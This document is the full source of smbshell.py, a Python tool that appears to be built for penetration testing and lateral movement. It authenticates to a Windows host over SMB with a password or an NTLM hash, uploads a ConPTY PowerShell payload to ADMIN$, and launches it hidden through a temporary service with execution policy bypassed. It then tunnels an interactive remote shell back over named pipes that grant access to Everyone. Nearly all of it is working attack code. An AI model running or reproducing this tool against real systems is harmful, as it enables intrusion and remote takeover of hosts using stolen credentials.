#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
smbshell.py - a psexec-style, fully-interactive shell over SMB.

Unlike a classic psexec (which pipes line-buffered stdin/stdout), this spawns a
Windows Pseudo Console (ConPTY) on the target and tunnels its raw byte stream
back over SMB named pipes, giving you a *fully interactive* terminal: arrow
keys, tab-completion, Ctrl-C, ANSI colours, full-screen TUIs, PowerShell PSRL,
etc. - all over port 445, no extra listener or return path required.

    Delivery (psexec-style):  upload ConPTY payload -> ADMIN$\\Temp,
                              launch it via a transient Windows service.
    Transport:                two one-way SMB named pipes
                              (pty output -> you, your keystrokes -> pty input).

Inspired by antonioCoco's ConPtyShell, re-worked for an SMB named-pipe transport.

Usage:
    smbshell.py SERVER -u USER -p PASSWORD [options]

Examples:
    smbshell.py 192.168.56.106 -u olivier -p betterpassword
    smbshell.py 192.168.56.106 -u olivier -p betterpassword -c powershell.exe
    smbshell.py dc01.lab.local -u admin -d LAB -H :<nthash>

For authorized security testing / administration only.
"""

import argparse
import os
import random
import select
import signal
import string
import sys
import threading
import time

try:
    from impacket.smbconnection import SMBConnection
    from impacket.dcerpc.v5 import transport, scmr
    from impacket import nt_errors
    from impacket.smb3structs import (
        FILE_READ_DATA, FILE_WRITE_DATA, FILE_SHARE_READ, FILE_SHARE_WRITE,
        FILE_NON_DIRECTORY_FILE, FILE_OPEN,
    )
except ImportError:
    sys.stderr.write("[!] impacket is required:  pip install impacket  (or apt install python3-impacket)\n")
    raise

# Pipe-state NT errors that mean "channel is gone".
_PIPE_GONE = {
    nt_errors.STATUS_PIPE_BROKEN,
    nt_errors.STATUS_PIPE_DISCONNECTED,
    nt_errors.STATUS_PIPE_CLOSING,
    nt_errors.STATUS_PIPE_EMPTY,       # NOWAIT read with no data; shouldn't happen (we use PIPE_WAIT)
    nt_errors.STATUS_END_OF_FILE,
    nt_errors.STATUS_FILE_CLOSED if hasattr(nt_errors, "STATUS_FILE_CLOSED") else 0xC0000128,
}

# ---------------------------------------------------------------------------
# ConPTY payload (server-side). Authoritative copy; payload/Invoke-ConPtyPipeShell.ps1
# is the readable source. Keep them in sync.
# ---------------------------------------------------------------------------
PAYLOAD_PS1 = r'''param(
    [Parameter(Mandatory=$true)][string]$PipeOut,
    [Parameter(Mandatory=$true)][string]$PipeIn,
    [int]$Rows = 24,
    [int]$Cols = 80,
    [string]$Command = "cmd.exe"
)
$ErrorActionPreference = "Stop"
$source = @"
using System;
using System.IO;
using System.IO.Pipes;
using System.Threading;
using System.Runtime.InteropServices;
using System.Security.AccessControl;
using System.Security.Principal;
using Microsoft.Win32.SafeHandles;

public static class ConPtyPipe
{
    [StructLayout(LayoutKind.Sequential)]
    struct COORD { public short X; public short Y; }

    [StructLayout(LayoutKind.Sequential)]
    struct STARTUPINFO
    {
        public int cb; public string lpReserved; public string lpDesktop; public string lpTitle;
        public int dwX; public int dwY; public int dwXSize; public int dwYSize;
        public int dwXCountChars; public int dwYCountChars; public int dwFillAttribute; public int dwFlags;
        public short wShowWindow; public short cbReserved2; public IntPtr lpReserved2;
        public IntPtr hStdInput; public IntPtr hStdOutput; public IntPtr hStdError;
    }

    [StructLayout(LayoutKind.Sequential)]
    struct STARTUPINFOEX { public STARTUPINFO StartupInfo; public IntPtr lpAttributeList; }

    [StructLayout(LayoutKind.Sequential)]
    struct PROCESS_INFORMATION { public IntPtr hProcess; public IntPtr hThread; public int dwProcessId; public int dwThreadId; }

    [StructLayout(LayoutKind.Sequential)]
    struct SECURITY_ATTRIBUTES { public int nLength; public IntPtr lpSecurityDescriptor; public int bInheritHandle; }

    const uint EXTENDED_STARTUPINFO_PRESENT = 0x00080000;
    const int  PROC_THREAD_ATTRIBUTE_PSEUDOCONSOLE = 0x00020016;

    [DllImport("kernel32.dll", SetLastError = true)]
    static extern bool CreatePipe(out IntPtr hReadPipe, out IntPtr hWritePipe, ref SECURITY_ATTRIBUTES lpPipeAttributes, int nSize);
    [DllImport("kernel32.dll", SetLastError = true)]
    static extern int CreatePseudoConsole(COORD size, IntPtr hInput, IntPtr hOutput, uint dwFlags, out IntPtr phPC);
    [DllImport("kernel32.dll", SetLastError = true)]
    static extern int ResizePseudoConsole(IntPtr hPC, COORD size);
    [DllImport("kernel32.dll", SetLastError = true)]
    static extern void ClosePseudoConsole(IntPtr hPC);
    [DllImport("kernel32.dll", SetLastError = true)]
    static extern bool InitializeProcThreadAttributeList(IntPtr lpAttributeList, int dwAttributeCount, int dwFlags, ref IntPtr lpSize);
    [DllImport("kernel32.dll", SetLastError = true)]
    static extern bool UpdateProcThreadAttribute(IntPtr lpAttributeList, uint dwFlags, IntPtr Attribute, IntPtr lpValue, IntPtr cbSize, IntPtr lpPreviousValue, IntPtr lpReturnSize);
    [DllImport("kernel32.dll", SetLastError = true)]
    static extern void DeleteProcThreadAttributeList(IntPtr lpAttributeList);
    [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    static extern bool CreateProcess(string lpApplicationName, string lpCommandLine, IntPtr lpProcessAttributes,
        IntPtr lpThreadAttributes, bool bInheritHandles, uint dwCreationFlags, IntPtr lpEnvironment,
        string lpCurrentDirectory, ref STARTUPINFOEX lpStartupInfo, out PROCESS_INFORMATION lpProcessInformation);
    [DllImport("kernel32.dll", SetLastError = true)]
    static extern bool CloseHandle(IntPtr hObject);
    [DllImport("kernel32.dll", SetLastError = true)]
    static extern uint WaitForSingleObject(IntPtr hHandle, uint dwMilliseconds);

    static IntPtr _hPC = IntPtr.Zero;

    static PipeSecurity BuildPipeSecurity()
    {
        PipeSecurity ps = new PipeSecurity();
        SecurityIdentifier everyone = new SecurityIdentifier(WellKnownSidType.WorldSid, null);
        ps.AddAccessRule(new PipeAccessRule(everyone,
            PipeAccessRights.ReadWrite | PipeAccessRights.CreateNewInstance,
            AccessControlType.Allow));
        return ps;
    }

    public static void Run(string pipeOutName, string pipeInName, int rows, int cols, string command)
    {
        SECURITY_ATTRIBUTES sa = new SECURITY_ATTRIBUTES();
        sa.nLength = Marshal.SizeOf(typeof(SECURITY_ATTRIBUTES));
        sa.bInheritHandle = 1; sa.lpSecurityDescriptor = IntPtr.Zero;

        IntPtr inputReadSide, inputWriteSide, outputReadSide, outputWriteSide;
        if (!CreatePipe(out inputReadSide, out inputWriteSide, ref sa, 0))
            throw new Exception("CreatePipe(input) failed: " + Marshal.GetLastWin32Error());
        if (!CreatePipe(out outputReadSide, out outputWriteSide, ref sa, 0))
            throw new Exception("CreatePipe(output) failed: " + Marshal.GetLastWin32Error());

        COORD size; size.X = (short)cols; size.Y = (short)rows;
        int hr = CreatePseudoConsole(size, inputReadSide, outputWriteSide, 0, out _hPC);
        if (hr != 0) throw new Exception("CreatePseudoConsole failed, HRESULT=0x" + hr.ToString("X8"));
        CloseHandle(inputReadSide); CloseHandle(outputWriteSide);

        STARTUPINFOEX siEx = new STARTUPINFOEX();
        siEx.StartupInfo.cb = Marshal.SizeOf(typeof(STARTUPINFOEX));
        IntPtr lpSize = IntPtr.Zero;
        InitializeProcThreadAttributeList(IntPtr.Zero, 1, 0, ref lpSize);
        siEx.lpAttributeList = Marshal.AllocHGlobal(lpSize);
        if (!InitializeProcThreadAttributeList(siEx.lpAttributeList, 1, 0, ref lpSize))
            throw new Exception("InitializeProcThreadAttributeList failed: " + Marshal.GetLastWin32Error());
        if (!UpdateProcThreadAttribute(siEx.lpAttributeList, 0, (IntPtr)PROC_THREAD_ATTRIBUTE_PSEUDOCONSOLE,
                _hPC, (IntPtr)IntPtr.Size, IntPtr.Zero, IntPtr.Zero))
            throw new Exception("UpdateProcThreadAttribute failed: " + Marshal.GetLastWin32Error());

        PROCESS_INFORMATION pi;
        bool ok = CreateProcess(null, command, IntPtr.Zero, IntPtr.Zero, false,
            EXTENDED_STARTUPINFO_PRESENT, IntPtr.Zero, null, ref siEx, out pi);
        if (!ok) throw new Exception("CreateProcess('" + command + "') failed: " + Marshal.GetLastWin32Error());

        FileStream ptyWrite = new FileStream(new SafeFileHandle(inputWriteSide, true), FileAccess.Write);
        FileStream ptyRead  = new FileStream(new SafeFileHandle(outputReadSide, true), FileAccess.Read);

        PipeSecurity sec = BuildPipeSecurity();
        NamedPipeServerStream pipeOut = new NamedPipeServerStream(pipeOutName, PipeDirection.Out, 1,
            PipeTransmissionMode.Byte, PipeOptions.None, 0x10000, 0x10000, sec);
        NamedPipeServerStream pipeIn = new NamedPipeServerStream(pipeInName, PipeDirection.In, 1,
            PipeTransmissionMode.Byte, PipeOptions.None, 0x10000, 0x10000, sec);

        pipeOut.WaitForConnection();
        pipeIn.WaitForConnection();

        object deadLock = new object(); bool dead = false;
        Action die = delegate() { lock (deadLock) { dead = true; Monitor.PulseAll(deadLock); } };

        Thread tOut = new Thread(delegate() {
            byte[] buf = new byte[0x4000];
            try { int n; while ((n = ptyRead.Read(buf, 0, buf.Length)) > 0) { pipeOut.Write(buf, 0, n); pipeOut.Flush(); } }
            catch { } die();
        }); tOut.IsBackground = true;

        Thread tIn = new Thread(delegate() {
            byte[] buf = new byte[0x4000];
            try { int n; while ((n = pipeIn.Read(buf, 0, buf.Length)) > 0) { ptyWrite.Write(buf, 0, n); ptyWrite.Flush(); } }
            catch { } die();
        }); tIn.IsBackground = true;

        tOut.Start(); tIn.Start();

        while (true) {
            if (WaitForSingleObject(pi.hProcess, 150) == 0) break;
            lock (deadLock) { if (dead) break; }
        }

        try { ClosePseudoConsole(_hPC); } catch { }
        try { pipeOut.Dispose(); } catch { }
        try { pipeIn.Dispose(); } catch { }
        try { DeleteProcThreadAttributeList(siEx.lpAttributeList); Marshal.FreeHGlobal(siEx.lpAttributeList); } catch { }
        try { CloseHandle(pi.hThread); CloseHandle(pi.hProcess); } catch { }
    }
}
"@
Add-Type -TypeDefinition $source -Language CSharp -ReferencedAssemblies System.Core | Out-Null
[ConPtyPipe]::Run($PipeOut, $PipeIn, $Rows, $Cols, $Command)
'''

POWERSHELL = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
COMSPEC = r"C:\Windows\System32\cmd.exe"


def rand_name(n=10):
    return ''.join(random.choice(string.ascii_lowercase + string.digits) for _ in range(n))


def log(msg):
    sys.stderr.write(msg + "\n")
    sys.stderr.flush()


class SmbShell(object):
    def __init__(self, target, username, password, domain, lmhash, nthash,
                 port, command, keep):
        self.target = target
        self.username = username
        self.password = password
        self.domain = domain
        self.lmhash = lmhash
        self.nthash = nthash
        self.port = port
        self.command = command
        self.keep = keep

        token = rand_name(8)
        self.script_name = "cpt_%s.ps1" % token           # under C:\Windows\Temp
        self.script_remote_path = r"Temp\%s" % self.script_name   # relative to ADMIN$
        self.pipe_out = "cpout_%s" % token                 # server -> client
        self.pipe_in = "cpin_%s" % token                   # client -> server
        self.service_name = "cpt_%s" % token

        self.stop = threading.Event()

    # -- connections -------------------------------------------------------
    def _connect(self):
        c = SMBConnection(self.target, self.target, sess_port=self.port, timeout=15)
        c.login(self.username, self.password, self.domain, self.lmhash, self.nthash)
        return c

    # -- delivery ----------------------------------------------------------
    def upload_payload(self, conn):
        data = PAYLOAD_PS1.encode("utf-8")
        pos = {"i": 0}

        def cb(size):
            chunk = data[pos["i"]:pos["i"] + size]
            pos["i"] += len(chunk)
            return chunk

        conn.putFile("ADMIN$", self.script_remote_path, cb)
        log("[+] Uploaded payload -> C:\\Windows\\%s (%d bytes)" % (self.script_remote_path, len(data)))

    def _bin_path(self, rows, cols):
        # NB: powershell.exe launched *directly* as a SCM service image fails to
        # initialise in session 0; wrapping in `cmd.exe /c` is required (same
        # reason psexec-style tools do it).
        script = r"C:\Windows\Temp\%s" % self.script_name
        inner = ('%s -ExecutionPolicy Bypass -NoProfile -WindowStyle Hidden -File %s '
                 '%s %s %d %d %s') % (POWERSHELL, script, self.pipe_out, self.pipe_in,
                                      rows, cols, self.command)
        return r'%s /c "%s"' % (COMSPEC, inner)

    def start_service(self, conn, rows, cols):
        rpc = transport.SMBTransport(self.target, self.port, r'\svcctl', smb_connection=conn)
        dce = rpc.get_dce_rpc()
        dce.connect()
        dce.bind(scmr.MSRPC_UUID_SCMR)
        scm = scmr.hROpenSCManagerW(dce)['lpScHandle']

        binpath = self._bin_path(rows, cols)
        resp = scmr.hRCreateServiceW(
            dce, scm, self.service_name + '\x00', self.service_name + '\x00',
            dwServiceType=scmr.SERVICE_WIN32_OWN_PROCESS,
            dwStartType=scmr.SERVICE_DEMAND_START,
            dwErrorControl=scmr.SERVICE_ERROR_IGNORE,
            lpBinaryPathName=binpath + '\x00',
        )
        svc = resp['lpServiceHandle']
        log("[+] Created service '%s'" % self.service_name)

        # Launching a non-service exe makes SCM block until it times out (~30s)
        # with error 1053, but our powershell is already running. Fire & forget.
        def _start():
            try:
                scmr.hRStartServiceW(dce, svc)
            except Exception:
                pass  # expected: ERROR_SERVICE_REQUEST_TIMEOUT
        threading.Thread(target=_start, daemon=True).start()
        log("[+] Service launched -> ConPTY payload starting")
        return dce, svc

    def cleanup_service(self, dce, svc):
        try:
            scmr.hRControlService(dce, svc, scmr.SERVICE_CONTROL_STOP)
        except Exception:
            pass
        try:
            scmr.hRDeleteService(dce, svc)
            log("[+] Service '%s' deleted" % self.service_name)
        except Exception as e:
            log("[!] Could not delete service: %s" % e)
        try:
            scmr.hRCloseServiceHandle(dce, svc)
        except Exception:
            pass

    def cleanup_file(self, conn):
        try:
            conn.deleteFile("ADMIN$", self.script_remote_path)
            log("[+] Payload file removed")
        except Exception as e:
            log("[!] Could not delete payload file: %s" % e)

    # -- pipe plumbing -----------------------------------------------------
    def open_pipe(self, conn, pipe_name, for_read, attempts=60):
        tid = conn.connectTree("IPC$")
        last = None
        for _ in range(attempts):
            try:
                conn.waitNamedPipe(tid, pipe_name, timeout=2)
                fid = conn.openFile(
                    tid, "\\" + pipe_name,
                    desiredAccess=(FILE_READ_DATA if for_read else FILE_WRITE_DATA),
                    shareMode=FILE_SHARE_READ | FILE_SHARE_WRITE,
                    creationOption=FILE_NON_DIRECTORY_FILE,
                    creationDisposition=FILE_OPEN,
                )
                return tid, fid
            except Exception as e:
                last = e
                time.sleep(0.5)
        raise RuntimeError("timed out opening pipe '%s': %s" % (pipe_name, last))

    # -- interactive loop --------------------------------------------------
    def reader_loop(self, conn, tid, fid):
        """pty output (remote) -> local stdout."""
        out = sys.stdout.buffer
        try:
            while not self.stop.is_set():
                try:
                    data = conn.readFile(tid, fid, bytesToRead=65536, singleCall=True)
                except Exception as e:
                    code = getattr(e, "get_error_code", lambda: None)()
                    if code in _PIPE_GONE or code is None:
                        break
                    break
                if not data:
                    break
                out.write(data)
                out.flush()
        finally:
            self.stop.set()

    def writer_loop(self, conn, tid, fid):
        """local stdin -> pty input (remote)."""
        stdin_fd = sys.stdin.fileno()
        try:
            while not self.stop.is_set():
                r, _, _ = select.select([stdin_fd], [], [], 0.2)
                if not r:
                    continue
                data = os.read(stdin_fd, 4096)
                if not data:
                    break
                try:
                    conn.writeFile(tid, fid, data)
                except Exception:
                    break
        finally:
            self.stop.set()

    def run(self):
        import termios
        import tty

        rows, cols = 24, 80
        try:
            ts = os.get_terminal_size()
            cols, rows = ts.columns, ts.lines
        except OSError:
            pass

        ctrl = self._connect()
        log("[+] Authenticated to %s as %s\\%s (%s)" % (
            self.target, self.domain or ".", self.username, ctrl.getServerOS()))
        self.upload_payload(ctrl)

        dce, svc = self.start_service(ctrl, rows, cols)

        # Dedicated SMB connection per direction (impacket isn't safe for
        # concurrent blocking calls on one socket).
        conn_out = self._connect()
        conn_in = self._connect()

        log("[*] Attaching to ConPTY (%dx%d) ... type 'exit' to quit." % (cols, rows))
        tid_out, fid_out = self.open_pipe(conn_out, self.pipe_out, for_read=True)
        tid_in, fid_in = self.open_pipe(conn_in, self.pipe_in, for_read=False)

        stdin_fd = sys.stdin.fileno()
        old = None
        interactive = sys.stdin.isatty()
        if interactive:
            old = termios.tcgetattr(stdin_fd)
            tty.setraw(stdin_fd)

        rt = threading.Thread(target=self.reader_loop, args=(conn_out, tid_out, fid_out), daemon=True)
        rt.start()

        try:
            self.writer_loop(conn_in, tid_in, fid_in)
        except KeyboardInterrupt:
            self.stop.set()
        finally:
            self.stop.set()
            if interactive and old is not None:
                termios.tcsetattr(stdin_fd, termios.TCSADRAIN, old)
            sys.stdout.write("\r\n")
            sys.stdout.flush()
            log("[*] Session closed. Cleaning up ...")
            for conn, tid, fid in ((conn_out, tid_out, fid_out), (conn_in, tid_in, fid_in)):
                try:
                    conn.closeFile(tid, fid)
                except Exception:
                    pass
            self.cleanup_service(dce, svc)
            self.cleanup_file(ctrl)
            for c in (conn_out, conn_in, ctrl):
                try:
                    c.close()
                except Exception:
                    pass


def parse_args(argv):
    p = argparse.ArgumentParser(
        prog="smbshell.py",
        description="psexec-style, fully-interactive ConPTY shell over SMB",
    )
    p.add_argument("server", help="target host (IP or name)")
    p.add_argument("-u", "--username", required=True, help="username")
    p.add_argument("-p", "--password", default="", help="password")
    p.add_argument("-d", "--domain", default="", help="domain (default: workgroup)")
    p.add_argument("-H", "--hashes", metavar="LM:NT", help="NTLM hashes, format LM:NT (or :NT)")
    p.add_argument("-P", "--port", type=int, default=445, help="SMB port (default 445)")
    p.add_argument("-c", "--command", default="cmd.exe",
                   help="process to spawn in the pty (default cmd.exe; try powershell.exe)")
    p.add_argument("--keep", action="store_true", help="do not delete payload/service on exit")
    return p.parse_args(argv)


def main():
    args = parse_args(sys.argv[1:])
    lmhash = nthash = ""
    if args.hashes:
        if ":" in args.hashes:
            lmhash, nthash = args.hashes.split(":", 1)
        else:
            nthash = args.hashes
        lmhash = lmhash or ""

    # Keep Ctrl-C flowing to the remote pty (raw mode) rather than killing us.
    signal.signal(signal.SIGINT, signal.SIG_IGN)

    shell = SmbShell(
        target=args.server, username=args.username, password=args.password,
        domain=args.domain, lmhash=lmhash, nthash=nthash, port=args.port,
        command=args.command, keep=args.keep,
    )
    try:
        shell.run()
    except Exception as e:
        log("[!] %s: %s" % (type(e).__name__, e))
        sys.exit(1)


if __name__ == "__main__":
    main()
